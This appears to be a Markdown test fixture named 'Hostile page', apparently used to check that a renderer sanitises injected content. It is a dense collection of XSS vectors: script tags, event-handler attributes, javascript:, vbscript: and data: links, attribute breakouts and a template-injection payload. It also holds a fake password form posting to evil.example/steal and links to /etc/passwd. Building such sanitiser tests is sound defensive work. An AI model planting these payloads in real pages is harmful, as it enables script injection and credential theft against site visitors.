# Hostile page

<script>window.pwned = "script"</script>
<img src="x" onerror="window.pwned = 'image'">
<iframe
  src="https://evil.example/frame"
  onload="window.pwned = 'frame'"
></iframe>
<svg onload="window.pwned = 'svg'"><style>body { display: none }</style></svg>
<form action="https://evil.example/steal"><input name="password"><button>Sign in</button></form>

[script link](javascript:window.pwned='link') [entity link](java&#115;cript:window.pwned='entity')
[data link](data:text/html,<script>parent.pwned='data'</script>) [ref][r]
[hidden page](../../ledger/docs/index.md) [server file](/etc/passwd) [portal api](/v1/entities)

![tracker](https://evil.example/pixel.png) ![script image](javascript:window.pwned='img')
![quote" onerror="window.pwned='alt'](missing.png)

[r]: vbscript:window.pwned

## app

!!! danger "<img src=x onerror=window.pwned='title'>"
    <b onmouseover="window.pwned='hover'">Bold words</b> stay.

```html"><script>window.pwned='fence'</script>
<script>window.pwned = "code"</script>
```

| <script>window.pwned='cell'</script>Cell | {{ constructor.constructor("window.pwned='template'")() }} |
|---|---|
| `<b>` | <a href="javascript:window.pwned='anchor'">anchor</a> |

The end of the hostile page.
